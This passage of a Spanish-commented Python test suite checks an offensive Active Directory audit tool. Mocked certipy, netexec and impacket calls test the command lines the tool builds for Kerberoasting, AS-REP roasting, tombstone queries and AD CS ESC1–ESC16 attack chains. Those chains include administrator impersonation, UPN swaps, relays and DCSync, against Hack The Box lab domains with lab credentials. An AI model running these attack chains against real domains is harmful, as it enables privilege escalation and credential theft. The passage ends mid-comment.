    assert any("certipy-ad find" in s["cmd"] for s in _cadres["steps"]), [s["cmd"] for s in _cadres["steps"]]
    assert any("certipy-ad" in n for n in _cadres["next"]), _cadres["next"]
    # cero 'certipy' pelado en los next-steps (todo reescrito a certipy-ad); -hashes se conserva
    assert not any(re.search(r"\bcertipy\b(?!-ad)", n) for n in _cadres["next"]), \
        [n for n in _cadres["next"] if re.search(r"\bcertipy\b(?!-ad)", n)]
    assert all(" -H " not in n for n in _cadres["next"] if "certipy-ad" in n), _cadres["next"]

    # certipy find + use_krb (NTLM restringido en el DC, credencial confirmada SOLO por Kerberos):
    # sin '-target' (el FQDN del DC), certipy no puede armar el SPN del TGS y falla con
    # KDC_ERR_S_PRINCIPAL_UNKNOWN (operator-reported en vivo, HTB Cicada: certipy avisó "Target
    # name (-target) not specified and Kerberos authentication is used" y luego "Server not found
    # in Kerberos database"). dc_host (FQDN ya capturado antes en el run, ver provided_creds_check)
    # se lo da.
    _krbc_cmds = []

    def _fake_ldap_krb_certipy(cmd, timeout=None, quiet=False, **kw):
        if cmd[0] == "FAKE_CERTIPY_KRB":
            _krbc_cmds.append(cmd)
            return 0, "[*] Finding certificate templates\n[*] Found 0 Certificate Authority(s)\n"
        if any(m in cmd for m in _ENUM_MODS):
            return 0, "LDAP 10.129.1.255 389 DC01 [+] (enum ok)"
        return 0, "LDAP 10.129.1.255 389 DC01 [+] cicada.vl\\Rosie.Powell:Cicada123"
    globals()["nxc_bin"], globals()["run_capture"], globals()["certipy_bin"] = (
        (lambda: "FAKE_NXC"), _fake_ldap_krb_certipy, (lambda: "FAKE_CERTIPY_KRB"))
    _krbc_res = _fp("reuse-ldap", "x", [389])
    try:
        _creds_enum(_krbc_res, "FAKE_NXC", "ldap", "10.129.1.255", "Rosie.Powell", "Cicada123",
                    False, False, True, 389, 389, None, domain="cicada.vl", use_krb=True,
                    dc_host="dc01.cicada.vl")
    finally:
        globals()["nxc_bin"], globals()["run_capture"], globals()["certipy_bin"] = (
            _real_nxc_bin2, _real_run_capture, _real_certipy_bin)
    assert len(_krbc_cmds) == 1
    assert "-target" in _krbc_cmds[0] and "dc01.cicada.vl" in _krbc_cmds[0], _krbc_cmds[0]
    assert "-k" in _krbc_cmds[0], _krbc_cmds[0]
    _kstep = next(s for s in _krbc_res["steps"] if "certipy find" in s["cmd"])
    assert "-target dc01.cicada.vl" in _kstep["cmd"], _kstep["cmd"]   # mostrado == ejecutado
    # Sin dc_host (no capturado todavía en este punto del run): se omite '-target' en vez de
    # colar un placeholder inválido — mismo criterio que el resto de parámetros opcionales.
    _krbc_res2 = _fp("reuse-ldap", "x", [389])
    globals()["nxc_bin"], globals()["run_capture"], globals()["certipy_bin"] = (
        (lambda: "FAKE_NXC"), _fake_ldap_krb_certipy, (lambda: "FAKE_CERTIPY_KRB"))
    _krbc_cmds.clear()
    try:
        _creds_enum(_krbc_res2, "FAKE_NXC", "ldap", "10.129.1.255", "Rosie.Powell", "Cicada123",
                    False, False, True, 389, 389, None, domain="cicada.vl", use_krb=True)
    finally:
        globals()["nxc_bin"], globals()["run_capture"], globals()["certipy_bin"] = (
            _real_nxc_bin2, _real_run_capture, _real_certipy_bin)
    assert "-target" not in _krbc_cmds[0], _krbc_cmds[0]

    # Regresión #G3: GetUserSPNs/GetNPUsers con '-k' (NTLM restringido en el DC) sin '-dc-host'
    # fallan contra un DC endurecido — impacket resuelve el nombre del DC con una sesión SMB
    # nula (utils.py: init_ldap_session/_get_machine_name), que con NTLM desactivado da "The
    # SMB request is not supported. Probably NTLM is disabled. Try to specify ... -dc-host".
    # Mismo dc_host que certipy ('-target', arriba) debe pasarse como '-dc-host'.
    _krbgp_cmds, _krbgs_cmds = [], []
    _real_impacket_suggest_g3 = globals()["_impacket_suggest_bin"]

    def _fake_impacket_suggest_g3(script):
        return {"GetNPUsers": "FAKE_GETNPUSERS_G3", "GetUserSPNs": "FAKE_GETUSERSPNS_G3"}.get(
            script, _real_impacket_suggest_g3(script))

    def _fake_ldap_krb_impacket_g3(cmd, timeout=None, quiet=False, **kw):
        if cmd[0] == "FAKE_GETNPUSERS_G3":
            _krbgp_cmds.append(cmd)
            return 0, "Impacket v0.13.1"
        if cmd[0] == "FAKE_GETUSERSPNS_G3":
            _krbgs_cmds.append(cmd)
            return 0, "Impacket v0.13.1"
        if any(m in cmd for m in _ENUM_MODS):
            return 0, "LDAP 10.129.1.255 389 DC01 [+] (enum ok)"
        return 0, "LDAP 10.129.1.255 389 DC01 [+] cicada.vl\\Rosie.Powell:Cicada123"
    globals()["nxc_bin"], globals()["run_capture"], globals()["_impacket_suggest_bin"] = (
        (lambda: "FAKE_NXC"), _fake_ldap_krb_impacket_g3, _fake_impacket_suggest_g3)
    _krbgp_res = _fp("reuse-ldap", "x", [389])
    try:
        _creds_enum(_krbgp_res, "FAKE_NXC", "ldap", "10.129.1.255", "Rosie.Powell", "Cicada123",
                    False, False, True, 389, 389, None, domain="cicada.vl", use_krb=True,
                    dc_host="dc01.cicada.vl")
    finally:
        globals()["nxc_bin"], globals()["run_capture"], globals()["_impacket_suggest_bin"] = (
            _real_nxc_bin2, _real_run_capture, _real_impacket_suggest_g3)
    assert len(_krbgp_cmds) == 1 and len(_krbgs_cmds) == 1
    assert "-dc-host" in _krbgp_cmds[0] and "dc01.cicada.vl" in _krbgp_cmds[0], _krbgp_cmds[0]
    assert "-dc-host" in _krbgs_cmds[0] and "dc01.cicada.vl" in _krbgs_cmds[0], _krbgs_cmds[0]
    assert "-k" in _krbgp_cmds[0] and "-k" in _krbgs_cmds[0]
    _g3_gstep = next(s for s in _krbgp_res["steps"] if "FAKE_GETNPUSERS_G3" in s["cmd"])
    assert "-dc-host dc01.cicada.vl" in _g3_gstep["cmd"]   # mostrado == ejecutado
    # Sin dc_host conocido todavía: se omite '-dc-host' (igual que certipy arriba), nunca un
    # placeholder inválido.
    _krbgp_cmds.clear(); _krbgs_cmds.clear()
    _krbgp_res2 = _fp("reuse-ldap", "x", [389])
    globals()["nxc_bin"], globals()["run_capture"], globals()["_impacket_suggest_bin"] = (
        (lambda: "FAKE_NXC"), _fake_ldap_krb_impacket_g3, _fake_impacket_suggest_g3)
    try:
        _creds_enum(_krbgp_res2, "FAKE_NXC", "ldap", "10.129.1.255", "Rosie.Powell", "Cicada123",
                    False, False, True, 389, 389, None, domain="cicada.vl", use_krb=True)
    finally:
        globals()["nxc_bin"], globals()["run_capture"], globals()["_impacket_suggest_bin"] = (
            _real_nxc_bin2, _real_run_capture, _real_impacket_suggest_g3)
    assert "-dc-host" not in _krbgp_cmds[0] and "-dc-host" not in _krbgs_cmds[0]

    # certipy find puede fallar a medio camino (Kerberos/LDAP/RPC) y CAPTURAR su propia excepción
    # en vez de relanzarla o salir con rc != 0 — bug real (operator-reported en vivo, HTB Cicada):
    # 'certipy-ad find -k' sin -target imprimía '[-] Got error: ...' y aun así terminaba con
    # rc==0, así que palantir lo marcaba como paso OK ("✓") sin haber enumerado NADA (0 plantillas,
    # 0 CAs) — el operador no tenía forma de distinguir "sin ESC" de "no se llegó a mirar". La
    # ESC8 real de Cicada (web enrollment sobre HTTP) solo salió al repetir el comando a mano con
    # '-target'. _certipy_find_failed detecta el marcador '[-] Got error:' de certipy.
    assert _certipy_find_failed("[-] Got error: Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN"
                                 "(Server not found in Kerberos database)\n")
    assert not _certipy_find_failed("[*] Finding certificate templates\n"
                                     "[*] Found 0 Certificate Authority(s)\n")
    assert not _certipy_find_failed("")

    def _fake_certipy_find_fail(cmd, timeout=None, quiet=False, **kw):
        if cmd[0] == "FAKE_CERTIPY_FAIL":
            return 0, "[-] Got error: Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN\n"
        if any(m in cmd for m in _ENUM_MODS):
            return 0, "LDAP 10.129.1.255 389 DC01 [+] (enum ok)"
        return 0, "LDAP 10.129.1.255 389 DC01 [+] cicada.vl\\Rosie.Powell:Cicada123"
    globals()["nxc_bin"], globals()["run_capture"], globals()["certipy_bin"] = (
        (lambda: "FAKE_NXC"), _fake_certipy_find_fail, (lambda: "FAKE_CERTIPY_FAIL"))
    _certfail_res = _fp("reuse-ldap", "x", [389])
    try:
        _creds_enum(_certfail_res, "FAKE_NXC", "ldap", "10.129.1.255", "Rosie.Powell", "Cicada123",
                    False, False, True, 389, 389, None, domain="cicada.vl", use_krb=True)
    finally:
        globals()["nxc_bin"], globals()["run_capture"], globals()["certipy_bin"] = (
            _real_nxc_bin2, _real_run_capture, _real_certipy_bin)
    _certfail_step = next(s for s in _certfail_res["steps"] if "certipy find" in s["cmd"])
    assert _certfail_step["ok"] is False, _certfail_step   # rc==0 pero NO ok: certipy no enumeró nada
    assert any("no llegó a enumerar" in t for _s, t in _certfail_res["findings"]), \
        _certfail_res["findings"]

    # LDAPS roto → reintento automático por LDAP plano (operator-reported en vivo, HTB Voleur: 636
    # 'tcpwrapped', certipy 5.1.0 moría con 'socket ssl wrapping error: [Errno 104] Connection reset
    # by peer' pese a llevar '-k -target dc.voleur.htb' y la credencial ya validada por Kerberos).
    # El nombre del flag se lee de la ayuda del certipy instalado ('-ldap-scheme' en v5).
    _real_sfc = dict(_CERTIPY_SCHEME_FLAG_CACHE)
    _CERTIPY_SCHEME_FLAG_CACHE.clear()
    _ldaps_cmds = []
    _CERT_OK_ESC1 = ("Certificate Authorities\n  0\n"
                     "    CA Name                             : voleur-DC-CA\n"
                     "    DNS Name                            : ca01.voleur.htb\n"
                     "Certificate Templates\n  0\n"
                     "    Template Name                       : VulnTpl\n"
                     "    [!] Vulnerabilities\n"
                     "      ESC1                              : Enrollee supplies subject and template allows client authentication.\n"
                     "    [*] Remarks\n"
                     "      ESC2 Target Template              : Template can be targeted as part of ESC2 exploitation.\n")

    def _fake_certipy_ldaps(cmd, timeout=None, quiet=False, **kw):
        if cmd[0] == "FAKE_CERTIPY_LDAPS":
            _ldaps_cmds.append(cmd)
            if "-h" in cmd:
                return 0, "usage: certipy find [-h] [-ldap-scheme ldap scheme] [-ldap-port port]"
            if "-ldap-scheme" in cmd:
                return 0, _CERT_OK_ESC1
            return 0, ("[!] KRB5CCNAME environment variable not set\n"
                       "[-] Got error: socket ssl wrapping error: [Errno 104] Connection reset by peer\n"
                       "[-] Use -debug to print a stacktrace")
        if any(m in cmd for m in _ENUM_MODS):
            return 0, "LDAP 10.129.232.130 389 DC [+] (enum ok)"
        return 0, "LDAP 10.129.232.130 389 DC [+] voleur.htb\\ryan.naylor:HollowOct31Nyt"
    globals()["nxc_bin"], globals()["run_capture"], globals()["certipy_bin"] = (
        (lambda: "FAKE_NXC"), _fake_certipy_ldaps, (lambda: "FAKE_CERTIPY_LDAPS"))
    _ldaps_res = _fp("reuse-ldap", "x", [389])
    try:
        _creds_enum(_ldaps_res, "FAKE_NXC", "ldap", "10.129.232.130", "ryan.naylor", "HollowOct31Nyt",
                    False, False, True, 389, 389, None, domain="voleur.htb", use_krb=True,
                    dc_host="dc.voleur.htb")
    finally:
        globals()["nxc_bin"], globals()["run_capture"], globals()["certipy_bin"] = (
            _real_nxc_bin2, _real_run_capture, _real_certipy_bin)
    _ldaps_finds = [c for c in _ldaps_cmds if "-h" not in c]
    assert len(_ldaps_finds) == 2 and "-ldap-scheme" not in _ldaps_finds[0], _ldaps_finds
    assert _ldaps_finds[1][_ldaps_finds[1].index("-ldap-scheme") + 1] == "ldap", _ldaps_finds[1]
    _ldaps_steps = [s for s in _ldaps_res["steps"] if "certipy find" in s["cmd"]]
    assert [s["ok"] for s in _ldaps_steps] == [False, True], _ldaps_steps
    assert "-ldap-scheme ldap" in _ldaps_steps[1]["cmd"] and "Connection reset" in _ldaps_steps[1]["note"], _ldaps_steps[1]
    assert not any("no llegó a enumerar" in t for _s, t in _ldaps_res["findings"]), _ldaps_res["findings"]
    assert any(sv == "info" and "LDAP plano" in t and "-ldap-scheme ldap" in t for sv, t in _ldaps_res["findings"]), _ldaps_res["findings"]
    assert any(sv == "critica" and "ESC1" in t and "ESC2" not in t for sv, t in _ldaps_res["findings"]), _ldaps_res["findings"]
    # Los comandos SUGERIDOS heredan lo que este DC necesita: Kerberos + LDAP plano; 'req' apunta al
    # host de la CA (DNS Name de la salida), no al DC; 'auth' (PKINIT, sin LDAP) no se toca.
    _ldaps_req = next(n for n in _ldaps_res["next"] if n.startswith("certipy req") and "ESC1" in n)
    assert "-k -target ca01.voleur.htb -ldap-scheme ldap" in _ldaps_req and "-template VulnTpl" in _ldaps_req, _ldaps_req
    _ldaps_auth = next(n for n in _ldaps_res["next"] if n.startswith("certipy auth"))
    assert " -k" not in _ldaps_auth and "-ldap-scheme" not in _ldaps_auth, _ldaps_auth
    assert not any("ESC2 paso" in n or "ESC3 paso" in n for n in _ldaps_res["next"]), _ldaps_res["next"]   # los Remarks no son hallazgos
    assert "_certipy_conn" not in _ldaps_res   # estado interno, no se persiste

    # Dominio SIN AD CS: certipy imprime igualmente la cabecera 'Certificate Authorities : [!] Could
    # not find any CAs' — antes eso bastaba para un 'AD CS presente (hay CA)' + el recordatorio de
    # ESC5/10/12/14 en cualquier dominio sin CA. Y contraseña VACÍA → '-no-pass' (con '-p ""' certipy
    # la pide por /dev/tty y deja el run parado).
    _noca_cmds = []

    def _fake_certipy_noca(cmd, timeout=None, quiet=False, **kw):
        if cmd[0] == "FAKE_CERTIPY_NOCA":
            _noca_cmds.append(cmd)
            return 0, ("[*] Finding certificate templates\n[*] Found 0 certificate templates\n"
                       "[*] Finding certificate authorities\n[*] Found 0 certificate authorities\n"
                       "[*] Enumeration output:\n"
                       "Certificate Authorities                 : [!] Could not find any CAs\n"
                       "Certificate Templates                   : [!] Could not find any certificate templates\n")
        if any(m in cmd for m in _ENUM_MODS):
            return 0, "LDAP 10.0.0.1 389 DC01 [+] (enum ok)"
        return 0, "LDAP 10.0.0.1 389 DC01 [+] corp.local\\blank:"
    globals()["nxc_bin"], globals()["run_capture"], globals()["certipy_bin"] = (
        (lambda: "FAKE_NXC"), _fake_certipy_noca, (lambda: "FAKE_CERTIPY_NOCA"))
    _noca_res = _fp("reuse-ldap", "x", [389])
    try:
        _creds_enum(_noca_res, "FAKE_NXC", "ldap", "10.0.0.1", "blank", "",
                    False, False, True, 389, 389, None, domain="corp.local")
    finally:
        globals()["nxc_bin"], globals()["run_capture"], globals()["certipy_bin"] = (
            _real_nxc_bin2, _real_run_capture, _real_certipy_bin)
    assert len(_noca_cmds) == 1 and "-no-pass" in _noca_cmds[0] and "-p" not in _noca_cmds[0], _noca_cmds
    assert next(s for s in _noca_res["steps"] if "certipy find" in s["cmd"])["ok"] is True
    assert not any("AD CS" in t for _s, t in _noca_res["findings"]), _noca_res["findings"]
    assert not any("ESC5/ESC10/ESC12/ESC14" in n for n in _noca_res["next"]), _noca_res["next"]

    # Timeout del find (rc None): no hay resultado → 'no llegó a enumerar', nunca "limpio". Y un
    # error de credencial/KDC NO dispara el reintento por LDAP plano (el canal no es el problema).
    def _fake_certipy_timeout(cmd, timeout=None, quiet=False, **kw):
        if cmd[0] == "FAKE_CERTIPY_TO":
            return None, "[*] Finding certificate templates"
        if any(m in cmd for m in _ENUM_MODS):
            return 0, "LDAP 10.0.0.1 389 DC01 [+] (enum ok)"
        return 0, "LDAP 10.0.0.1 389 DC01 [+] corp.local\\u:p"
    globals()["nxc_bin"], globals()["run_capture"], globals()["certipy_bin"] = (
        (lambda: "FAKE_NXC"), _fake_certipy_timeout, (lambda: "FAKE_CERTIPY_TO"))
    _cto_res = _fp("reuse-ldap", "x", [389])
    try:
        _creds_enum(_cto_res, "FAKE_NXC", "ldap", "10.0.0.1", "u", "p",
                    False, False, True, 389, 389, None, domain="corp.local")
    finally:
        globals()["nxc_bin"], globals()["run_capture"], globals()["certipy_bin"] = (
            _real_nxc_bin2, _real_run_capture, _real_certipy_bin)
        _CERTIPY_SCHEME_FLAG_CACHE.clear()
        _CERTIPY_SCHEME_FLAG_CACHE.update(_real_sfc)
    assert next(s for s in _cto_res["steps"] if "certipy find" in s["cmd"])["ok"] is False
    assert any(sv == "media" and "no llegó a enumerar" in t and "timeout" in t and "-dc-only" in t
               for sv, t in _cto_res["findings"]), _cto_res["findings"]
    assert sum(1 for s in _certfail_res["steps"] if "certipy find" in s["cmd"]) == 1, _certfail_res["steps"]   # KDC_ERR_*: sin reintento

    # Objetos ELIMINADOS de AD dentro de la enum LDAP con credencial: se CONSULTA ('-M tombstone',
    # solo lectura) y la restauración queda como paso MANUAL — nunca se ejecuta ACTION=restore.
    # Tres desenlaces: legible con objetos (hallazgo), no legible (NADA de hallazgo, y la nota dice
    # que eso no equivale a "no hay") y un nxc sin el módulo (ldapsearch manual con el control).
    _ldap_pw_seen = []

    def _tomb_run(tomb_out, ldif=None, secret="Secret123", is_hash=False, have_sd=False):
        cmds = []
        _real_have = globals()["have"]

        def _fake(cmd, timeout=None, quiet=False, **kw):
            cmds.append(cmd)
            if cmd[0] == "ldapsearch" and "-y" in cmd:
                _ldap_pw_seen.append(Path(cmd[cmd.index("-y") + 1]).read_bytes())
            if cmd[0] == "ldapsearch" and "(isDeleted=TRUE)" in cmd:
                return 0, ldif or ""
            if "tombstone" in cmd:
                return 0, tomb_out
            if any(m in cmd for m in _ENUM_MODS):
                return 0, "LDAP 10.0.0.1 389 DC01 [+] (enum ok)"
            return 0, "LDAP 10.0.0.1 389 DC01 [+] corp.local\\svc_restore:Secret123"
        globals()["nxc_bin"], globals()["run_capture"], globals()["certipy_bin"] = (
            (lambda: "FAKE_NXC"), _fake, (lambda: None))
        globals()["have"] = lambda t: (ldif is not None) if t == "ldapsearch" else _real_have(t)
        _real_sd = globals()["_secretsdump_bin"]
        if have_sd:
            globals()["_secretsdump_bin"] = lambda: "FAKE_SECRETSDUMP"
        res = _fp("reuse-ldap", "x", [389])
        try:
            _creds_enum(res, "FAKE_NXC", "ldap", "10.0.0.1", "svc_restore", secret,
                        is_hash, False, True, 389, 389, None, domain="corp.local")
        finally:
            globals()["nxc_bin"], globals()["run_capture"], globals()["certipy_bin"] = (
                _real_nxc_bin2, _real_run_capture, _real_certipy_bin)
            globals()["have"] = _real_have
            globals()["_secretsdump_bin"] = _real_sd
        return res, cmds

    _tres, _tcmds = _tomb_run(_tomb_found)
    assert sum(1 for c in _tcmds if "tombstone" in c) == 1, _tcmds
    assert not any("ACTION=restore" in " ".join(c) or "ACTION=delete" in " ".join(c) for c in _tcmds), _tcmds
    _tstep = next(s for s in _tres["steps"] if "-M tombstone" in s["cmd"])
    assert _tstep["ok"] is True and _tstep["cmd"].endswith("-M tombstone"), _tstep
    assert any(sv == "alta" and "ELIMINADO(S)" in t and "j.doe" in t for sv, t in _tres["findings"]), _tres["findings"]
    _trest = [n for n in _tres["next"] if "ACTION=restore" in n]
    assert len(_trest) == 2 and "ID=1c6b1deb-c372-4cbb-87b1-15031de169db" in _trest[0] and "paso MANUAL" in _trest[0], _trest
    assert "Restore-ADObject -Identity '1c6b1deb-c372-4cbb-87b1-15031de169db'" in _trest[0], _trest[0]
    assert any("Get-ADOptionalFeature" in n for n in _tres["next"]), _tres["next"]

    _tres_h, _ = _tomb_run(_tomb_hidden)
    _tstep_h = next(s for s in _tres_h["steps"] if "-M tombstone" in s["cmd"])
    assert _tstep_h["ok"] is False and "NO significa" in _tstep_h["note"], _tstep_h
    assert not any("ELIMINADO" in t for _s, t in _tres_h["findings"]), _tres_h["findings"]
    assert not any("tombstone" in n or "Deleted Objects" in n for n in _tres_h["next"]), _tres_h["next"]

    _tres_e, _ = _tomb_run(_tomb_empty)
    assert next(s for s in _tres_e["steps"] if "-M tombstone" in s["cmd"])["ok"] is True
    assert not any("ELIMINADO" in t for _s, t in _tres_e["findings"]), _tres_e["findings"]

    _tres_n, _ = _tomb_run("[-] Module not found: tombstone")
    assert not any("ELIMINADO" in t for _s, t in _tres_n["findings"]), _tres_n["findings"]
    _tman = [n for n in _tres_n["next"] if n.startswith("ldapsearch") and "1.2.840.113556.1.4.417" in n]
    assert len(_tman) == 1 and "'CN=Deleted Objects,DC=corp,DC=local'" in _tman[0] and "svc_restore@corp.local" in _tman[0], _tman
    assert "Secret123" not in _tman[0], _tman[0]

    # Error REAL de una release de nxc sin el módulo (argparse; pegado por el operador desde Kali):
    # a fecha de v1.5.1 'tombstone' solo existe en la rama de desarrollo de NetExec. Con ldapsearch
    # disponible se hace la MISMA consulta de solo lectura (control Show Deleted) y se parsea el LDIF.
    _tomb_argparse = ("usage: nxc [-M MODULE] [-o MODULE_OPTION [MODULE_OPTION ...]] [-L [LIST_MODULES]] [--options]\n"
                      "nxc: error: argument -M/--module: invalid choice: 'tombstone' (choose from 'adcs', 'maq', 'zerologon')")
    assert _parse_nxc_tombstone(_tomb_argparse)["status"] == "nomodule"
    _tomb_ldif = ("# extended LDIF\n#\n# LDAPv3\n\n"
                  "# Deleted Objects, corp.local\ndn: CN=Deleted Objects,DC=corp,DC=local\n\n"
                  "# John Doe\\0ADEL:1c6b1deb-c372-4cbb-87b1-15031de169db, Deleted Objects, corp.local\n"
                  "dn: CN=John Doe\\0ADEL:1c6b1deb-c372-4cbb-87b1-15031de169db,CN=Deleted Objects,DC=corp,DC=local\n"
                  "description:: U29wb3J0ZSBkZSBzZWd1bmRhIGzDrW5lYQ==\n"
                  "sAMAccountName: j.doe\n"
                  "lastKnownParent: OU=Soporte,DC=corp,DC=local\n\n"
                  "# search result\nsearch: 2\nresult: 0 Success\n\n# numResponses: 3\n# numEntries: 2\n")
    _tl = _parse_ldif_tombstone(_tomb_ldif)
    assert _tl["status"] == "found" and _tl["objects"] == [{
        "sam": "j.doe", "name": "John Doe", "description": "Soporte de segunda línea",
        "dn": "CN=John Doe\\0ADEL:1c6b1deb-c372-4cbb-87b1-15031de169db,CN=Deleted Objects,DC=corp,DC=local",
        "id": "1c6b1deb-c372-4cbb-87b1-15031de169db", "parent": "OU=Soporte,DC=corp,DC=local"}], _tl
    assert _parse_ldif_tombstone("dn: CN=Deleted Objects,DC=corp,DC=local\n\nresult: 0 Success\n")["status"] == "empty"
    assert _parse_ldif_tombstone("search: 2\nresult: 32 No such object\n")["status"] == "hidden"
    assert _parse_ldif_tombstone("search: 2\nresult: 0 Success\n\n# numResponses: 1\n")["status"] == "hidden"
    assert _parse_ldif_tombstone("ldap_bind: Invalid credentials (49)\n")["status"] == "unknown"
    assert _parse_ldif_tombstone("")["status"] == "unknown"
    _tres_l, _tcmds_l = _tomb_run(_tomb_argparse, ldif=_tomb_ldif)
    _tls = [c for c in _tcmds_l if c[0] == "ldapsearch" and "(isDeleted=TRUE)" in c]
    assert len(_tls) == 1 and "!1.2.840.113556.1.4.417" in _tls[0] and "CN=Deleted Objects,DC=corp,DC=local" in _tls[0], _tls
    assert "Secret123" not in _tls[0], _tls[0]                                   # contraseña por -y FICHERO, no en argv
    assert any(sv == "alta" and "ELIMINADO(S)" in t and "j.doe" in t for sv, t in _tres_l["findings"]), _tres_l["findings"]
    _trest_l = [n for n in _tres_l["next"] if "1c6b1deb" in n]
    assert len(_trest_l) == 1 and _trest_l[0].startswith("Restore-ADObject -Identity '1c6b1deb") and "-M tombstone" not in _trest_l[0], _trest_l
    _tsteps_l = [s for s in _tres_l["steps"] if "tombstone" in s["cmd"] or "isDeleted" in s["cmd"]]
    assert [s["ok"] for s in _tsteps_l] == [False, True] and "Secret123" not in _tsteps_l[1]["cmd"], _tsteps_l
    # Regresión (auditoría LDAP C1): 'ldapsearch -y FICHERO' usa el contenido ÍNTEGRO como
    # contraseña. El fichero de 'nxc -p' acaba en '\n' y se reutilizaba → cada bind mandaba
    # 'Secret123\n' ("Invalid credentials"), 12 fallos seguidos sobre la cuenta recién validada
    # (riesgo de bloqueo). El de ldapsearch es otro fichero, SIN salto de línea final.
    assert _ldap_pw_seen and all(b == b"Secret123" for b in _ldap_pw_seen), _ldap_pw_seen
    # Regresión (auditoría LDAP C2): con pass-the-hash (sin fichero de contraseña → sin bloque
    # ldapsearch) y secretsdump presente, la sugerencia de daclread de DCSync usaba un `base_dn`
    # que solo se asignaba dentro del bloque ldapsearch → UnboundLocalError que tumbaba TODA la
    # fase de credenciales aportadas. Ahora el DN base existe siempre.
    _ldap_pw_seen.clear()
    _tres_pth, _tcmds_pth = _tomb_run(_tomb_empty, ldif=_tomb_ldif, secret="aad3b435b51404eeaad3b435b51404ee",
                                      is_hash=True, have_sd=True)
    assert not _ldap_pw_seen and not any(c[0] == "ldapsearch" for c in _tcmds_pth), _tcmds_pth   # sin clave en claro no hay bind simple
    assert any("TARGET_DN=" in n and "DC=CORP,DC=LOCAL" in n and "RIGHTS=DCSync" in n for n in _tres_pth["next"]), _tres_pth["next"]

    # Fixture multi-ESC (2.10.0 G6/7/8 + 2.20.0 G9/10 + 2.21.0 G11-15): ESC2/3/4/7/9/11/13/15/16 →
    # agente Any-Purpose on-behalf-of (ESC2), agente de inscripción (ESC3), reescritura a ESC1 (ESC4),
    # relay RPC (ESC11), issuance policy (ESC13), CA-officer + backup/certsync (ESC7), UPN-swap (ESC9),
    # EKUwu/-application-policies (ESC15), SID-off a nivel CA (ESC16), + recordatorio de los que certipy
    # NO detecta (ESC5/10/12/14). Todo sugerencia MANUAL, nunca ejecutado. SIN ESC1/ESC6 aquí: comprueba
    # que el req genérico NO mete -upn y que, aun así, el paso 2/2 de ESC4 sí lo lleva por su cuenta.
    def _fake_ldap_multi_esc(cmd, timeout=None, quiet=False, **kw):
        if cmd[0] == "FAKE_CERTIPY":
            return 0, ("[*] Finding certificate templates\n"
                       "[!] Vulnerable Certificate Templates: ESC2, ESC3, ESC4, ESC7, ESC9, ESC11, ESC13, ESC15, ESC16\n"
                       "    Template Name                      : WebServer\n"
                       "[*] Found 1 Certificate Authority(s)\n"
                       "Certificate Authorities\n    0\n      CA Name  : corp-DC01-CA\n")
        if any(m in cmd for m in _ENUM_MODS):
            return 0, "LDAP 10.0.0.1 389 DC01 [+] (enum ok)"
        return 0, "LDAP 10.0.0.1 389 DC01 [+] inlanefreight\\wwhite:Secret123"

    globals()["nxc_bin"], globals()["run_capture"], globals()["certipy_bin"] = (
        (lambda: "FAKE_NXC"), _fake_ldap_multi_esc, (lambda: "FAKE_CERTIPY"))
    try:
        _meres = provided_creds_check("10.0.0.1", [{"port": 389, "name": "ldap"}, {"port": 88, "name": "kerberos-sec"}],
                                      [("wwhite", "Secret123")], domain="inlanefreight.local")
    finally:
        globals()["nxc_bin"], globals()["run_capture"], globals()["certipy_bin"] = (
            _real_nxc_bin2, _real_run_capture, _real_certipy_bin)
    _mefind = next(r for r in _meres if r["proto"] == "reuse-ldap")
    assert any("certipy relay" in n and "rpc://10.0.0.1" in n and "corp-DC01-CA" in n for n in _mefind["next"])   # ESC11
    assert any("ESC13" in n and "msDS-OIDToGroupLink" in n and "WebServer" in n for n in _mefind["next"])          # ESC13
    assert any("-add-officer" in n and "corp-DC01-CA" in n for n in _mefind["next"])                               # ESC7
    assert any("-backup" in n and "certsync" in n for n in _mefind["next"])                                        # ESC7 G8
    # 2.20.0 G9: ESC3 — cadena de DOS pasos con -on-behalf-of (el 'certipy req' genérico NO la cubre)
    assert any("ESC3 paso 1/2" in n for n in _mefind["next"])
    _esc3_s2 = next(n for n in _mefind["next"] if "ESC3 paso 2/2" in n)
    assert "-on-behalf-of 'INLANEFREIGHT\\administrator'" in _esc3_s2 and "-pfx wwhite.pfx" in _esc3_s2
    assert "-template User" in _esc3_s2   # plantilla destino que admite agente
    # 2.20.0 G10: ESC4 — reescribe la plantilla a ESC1 (write/activo) y LUEGO explota con -upn
    assert any("ESC4 paso 1/2" in n and "-write-default-configuration" in n for n in _mefind["next"])
    _esc4_s2 = next(n for n in _mefind["next"] if "ESC4 paso 2/2" in n)
    assert "-upn administrator@inlanefreight.local" in _esc4_s2 and "WebServer" in _esc4_s2
    # …y como NO hay ESC1/ESC6 en este fixture, el 'certipy req' genérico (el adjunto al hallazgo
    # crítico) NO debe meter -upn: solo el paso 2/2 de ESC4 lo lleva, por su cuenta.
    _adcs_key_me = next(t for s, t in _mefind["findings"] if s == "critica" and "plantilla(s) vulnerable" in t)
    _gen_req = next(c for c in _mefind.get("_cmd_for", {}).get(_adcs_key_me, []) if "certipy req" in c)
    assert "-upn" not in _gen_req, _gen_req
    # 2.21.0 G11: ESC2 — EKU Any Purpose → agente/on-behalf-of (misma mecánica que ESC3, 2 pasos)
    assert any("ESC2 paso 1/2" in n for n in _mefind["next"])
    _esc2_s2 = next(n for n in _mefind["next"] if "ESC2 paso 2/2" in n)
    assert "-on-behalf-of 'INLANEFREIGHT\\administrator'" in _esc2_s2 and "-pfx wwhite.pfx" in _esc2_s2
    # 2.21.0 G12: ESC9 — UPN-swap de una víctima (account update), req -k como ella, restaurar, auth
    # con -username/-domain (el cert no trae SID). Verbatim de la wiki de certipy. Exactamente 3 next.
    _esc9 = [n for n in _mefind["next"] if "ESC9 paso" in n]
    assert len(_esc9) == 3, _esc9
    assert any("certipy account" in n and "-upn administrator " in n and "-user VICTIMA update" in n for n in _esc9)
    assert any("certipy req -k" in n and "administrator.pfx" in n for n in _esc9)
    assert any("-username administrator -domain inlanefreight.local" in n for n in _esc9)
    # 2.21.0 G13: ESC15/EKUwu — '-application-policies' (UN guion, valor por NOMBRE), escenarios A y B
    _esc15 = [n for n in _mefind["next"] if "ESC15" in n]
    assert any("-application-policies 'Client Authentication'" in n for n in _esc15)        # escenario A
    assert any("-application-policies 'Certificate Request Agent'" in n for n in _esc15)    # escenario B
    assert not any("--application-policies" in n for n in _mefind["next"])   # NUNCA doble guion (bug de muchas guías)
    # 2.21.0 G14: ESC16 — como ESC9 pero a nivel CA (cualquier plantilla de auth cliente). UPN
